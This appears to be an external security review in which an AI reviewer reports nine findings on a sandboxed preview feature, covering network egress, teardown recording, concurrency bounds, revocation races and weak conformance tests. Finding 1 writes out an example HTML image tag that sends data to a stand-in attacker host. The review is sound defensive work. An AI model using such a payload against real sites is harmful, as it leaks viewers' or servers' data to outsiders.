# External review of R32, codex, 2026-12-17

A review of the policy-granted view of a run's change. The verdicts are in
`2026-12-17-R32-sandbox-preview-triage.md`.

## Source

- **Reviewer:** gpt-6-astra. Family: codex. A headless `codex exec` run under
  a read-only sandbox, with recorded approval policy `never`, in an empty
  scratch working directory and a scratch config home holding only
  `auth.json`, with an environment of `CODEX_HOME` alone. The pre-run listing
  of both is the manifest's `cleanRoom`.
- **Cross-family agreement:** gemini also raised findings 3 (its 4, and its 3
  for the untested bound), 6 (its 7) and 9 (its 6). Findings 1, 2, 4, 5, 7
  and 8 it raised alone.
- **Date:** 2026-12-17
- **Bundle:** `2026-12-17-R32-sandbox-preview-review-bundle.txt`, SHA-256
  `6e985a7cc9dae8d81a993dc19cf3236e1496ccbc9c705b1ccbb0e5426e9ad6dc`, base
  `7ae930cf` (`reviewed/R116`), head `4150fadc` (the unit's tip with `v2`
  merged in). It held every new file in full and every modified file as a
  function-context diff; `docs/decisions/`, `docs/reviews/`, `docs/plan/` and
  `pnpm-lock.yaml` were left out. Prompt:
  `2026-12-17-R32-sandbox-preview-review-prompt.txt`.
- **Prior context and lookups:** it disclosed no prior context, and one
  lookup of browser documentation on Content-Security-Policy. This is its own
  report and cannot be checked independently. It said it ran nothing.
- **Coverage, and any gap:** items 1, 2, 3, 4, 6 and 7 answered. Item 5, ways
  the configuration can be satisfied without doing what it appears to do, was
  not answered by name.
- **Citations:** line numbers refer to positions in the bundle, not the
  repository. Each was used as a hint and the construct it describes was
  opened.

---

BASE: 7ae930cf  
HEAD: 4150fadc  
packages/vault/src/types.ts  
d6f34c1f3304b0d50c2670be32440b5d

No prior project context. I reviewed the inline bundle and looked up browser CSP documentation only; I did not search for the project or author. Execution was blocked by the environment, so the bypasses and mutations below are source-based assessments, not executed reproductions. I could not independently verify the attachment’s SHA-256.

1. **packages/api/src/preview.ts:35 — factually wrong — high — “sandbox” does not make served content inert against network access.**

   Serve HTML containing `<img src="https://attacker.example/collect?data=...">`, with the query containing data the sandbox can read. The browser makes that request without running JavaScript. CSS resource requests provide another construction. The sandbox’s lack of egress does not constrain the viewer’s browser.

   The registry’s inertness assertion checks header strings with an HTTP client; it never renders the hostile document. This construction therefore preserves every tested header. CSP’s document sandbox and its resource-fetch restrictions are separate mechanisms. [CSP specification](https://www.w3.org/TR/CSP3/#directive-sandbox)

   **Resolution:** define and enforce a resource-fetch policy, starting from `default-src 'none'`, with narrowly scoped allowances for preview assets. Add browser tests observing external requests and requests outside the preview route. This does **not** establish theft of the API token; the demonstrated leak is browser-mediated transmission of server-selected data.

2. **packages/api/src/preview.ts:277, :293 — factually wrong — high — failed destruction is recorded as successful closure.**

   `#destroy` converts a rejected `sandbox.destroy()` into a fulfilled promise. `#finish` then writes `preview-closed`, deletes the entry, and lets DELETE succeed or approval continue. If removal failed while a container remained alive, the record falsely says the view ended. The cached destruction promise prevents another attempt through this entry.

   This requires an operational removal failure, not a malicious provider. The thirteen assertions exercise successful teardown and never inject this failure. The provider also discards returned removal errors for its probe containers in `#dismantle`, so client-removal failures can disappear before reaching `Previews`.

   **Resolution:** distinguish revocation from confirmed destruction. Preserve unresolved resources, report cleanup failure durably, retry cleanup, and record successful closure only after confirming removal. Test sandbox and client removal failures separately.

3. **packages/sandbox/src/local/view.ts:247 — factually wrong — medium — concurrent reads bypass the advertised ten-second bound and have no queue limit.**

   `ask()` immediately appends a waiter and writes another request, ignoring stream backpressure. The client processes requests serially; its ten-second timer starts only when each request reaches `send()`.

   A server that stalls each answer, combined with many concurrent authenticated reads, makes later requests wait multiples of ten seconds. Host-side waiters and buffered writes grow without a bound, and disconnecting the caller does not remove its queued request.

   The registry exercises neither this queue nor slow responses. Removing the response timer would likewise leave all thirteen assertions’ ordinary responses unaffected.

   **Resolution:** bound outstanding reads, include queue time in the deadline, respect backpressure, and cancel abandoned requests. Test concurrent slow reads and disconnected callers.

4. **packages/sandbox/src/local/provider.ts:765 — factually wrong — medium — sandbox death is detected only when somebody reads.**

   The container-running check occurs only after a `no-response` answer. Kill the sandbox after opening, then send no more requests: the client remains waiting on stdin, `view.ended` remains unresolved, and cleanup waits until the lifetime timer.

   The registry’s sandbox-death case explicitly performs a read after killing the container. That read supplies the missing detection, so the assertion passes while spontaneous closure without readership is broken.

   **Resolution:** independently observe container termination and remove its client. Test death followed by no reads, requiring cleanup and a closing record promptly.

5. **packages/api/src/preview.ts:216 — factually wrong — medium — an in-flight successful read is not checked again after revocation.**

   Start a read, then close or approve while the server delays its answer. `end()` sets `entry.stopped`, but destruction takes asynchronous steps. An answer arriving during those steps still follows the success path: the stopped-state check exists only in the exception handler. The API can consequently return sandbox bytes after revocation began.

   The closure assertions finish their successful read before closing. They do not cover this interleaving.

   **Resolution:** establish a defined revocation point, reject successful answers completing after it, and coordinate outstanding reads with closing-record accounting. Add a deterministic delayed-response race test. Confidence is high in the missing check; exact observable timing needs a Docker reproduction.

6. **packages/api/src/preview.ts:202 — factually wrong — medium — the “recorded before read” assertion misses early publication.**

   A realistic regression is moving `entry.view = view` above the awaited `recordDecision`. During a delayed record write, a concurrent GET can then receive bytes before the opening is durable.

   All thirteen assertions would still pass: the normal case waits for POST to finish before reading; the failing-store case also waits for POST’s failure and cleanup before attempting its read. Neither observes the vulnerable interval.

   **Resolution:** block the opening-record write with a latch, attempt a concurrent read, and prove no request reaches the sandbox until the write succeeds. Repeat with the write subsequently failing.

7. **packages/conformance/src/registry/preview.ts:292 — factually wrong — medium — container absence checks turn inspection errors into proof of removal.**

   `gone()` interprets every rejected Docker inspection as “absent.” A daemon connection error, timeout, or permission failure therefore satisfies the removal check. `clientsOf()` similarly turns failed inspections into empty network modes and excludes those clients.

   Some refusal tests discover client names only after cleanup. A leaked client omitted by that discovery is never checked.

   **Resolution:** distinguish a positively identified missing container from an inspection failure. Capture client identities before teardown, and propagate all other inspection errors. These are fail-open subchecks, although surrounding operations may independently fail during a prolonged daemon outage.

8. **packages/conformance/src/registry/preview.ts:35 — unclear — medium — “one port and nothing else” overstates the enforceable boundary.**

   The fixture itself exposes the construction: `/second` forwards to port 9090 and returns `SECOND_BODY`. The assertion requires this to succeed. An adversarial granted server can similarly serve files available inside its sandbox or perform other loopback operations.

   The implementation can constrain the trusted client’s **direct connection destination**. It cannot constrain the provenance or effects of responses produced by an arbitrary server at that destination.

   **Resolution:** state that narrower transport guarantee explicitly. If indirect access is forbidden, the current architecture cannot enforce the requirement merely by fixing the client’s port. This is a framing issue, not evidence of host or Vault access.

9. **packages/conformance/src/registry/preview.ts:458 — factually wrong — low — harmless hardening breaks the mount assertion.**

   The client inspection must equal one exact string, including UID/GID `65534:65534` and the precise security-option list. Changing to another valid unprivileged UID, or adding an appropriate security restriction, fails despite preserving the named isolation property.

   **Resolution:** assert the security properties independently: no mounts, read-only root, non-root identity, dropped capabilities, no privilege escalation, and separate PID namespace. Permit additional restrictions.

The following mechanisms look sound within the stated trust boundary:

- **Admission-bound default denial:** policy validation normalizes absent grants to null, and opening reads the admitted policy rather than today’s policy file.
- **Request credential separation:** the HTTP layer constructs a fresh `{ method, path }`; the client constructs its own HTTP request. Caller headers have no forwarding path.
- **Direct destination restriction:** fixed loopback host and port, origin-form path validation, and no redirect-following keep the trusted client’s connections constrained.
- **Opening-record ordering in the current implementation:** `entry.view` becomes reachable only after the record write succeeds. Finding 6 concerns its insufficient regression test.
- **Judgement separation:** preview operations write decisions rather than evidence or state, and the shown report/outcome readers exclude those decisions.

I found no entire assertion that is purely tautological. There are narrower vacuous/error-as-success checks, especially container discovery and absence checking.

The casts and predicates shown do not establish an additional attacker-controlled TypeScript escape: the attacker cannot execute code in the runtime, supply providers, or augment its modules. `ViewRead` is checked at runtime; policy is revalidated; client output is shape-checked. Treating declaration merging or arbitrary malicious providers as exploits would contradict the supplied threat model.

The adversarial framing is appropriate, but it should separate **direct transport authority**, **browser authority**, and **lifecycle/audit guarantees**. The present tests establish substantially more about the first than the other two.